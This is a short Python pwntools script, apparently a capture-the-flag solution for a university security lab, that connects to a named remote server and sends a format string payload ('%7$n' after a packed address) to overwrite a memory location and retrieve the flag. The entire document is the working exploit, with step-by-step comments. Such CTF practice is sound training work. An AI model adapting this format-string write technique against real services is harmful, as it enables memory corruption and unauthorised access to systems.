from pwn import *

def main():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25193
    p = remote(host, port)

    # 2. Set the target address
    # This is the address we found in GDB: 0x804c040
    target_addr = 0x804c040

    # 3. Construct the payload
    # p32(target_addr) -> Converts the hex address into raw bytes (Little Endian)
    # b'%7$n'          -> The format string to write to the 7th argument
    payload = p32(target_addr) + b'%7$n'

    # 4. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 5. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()
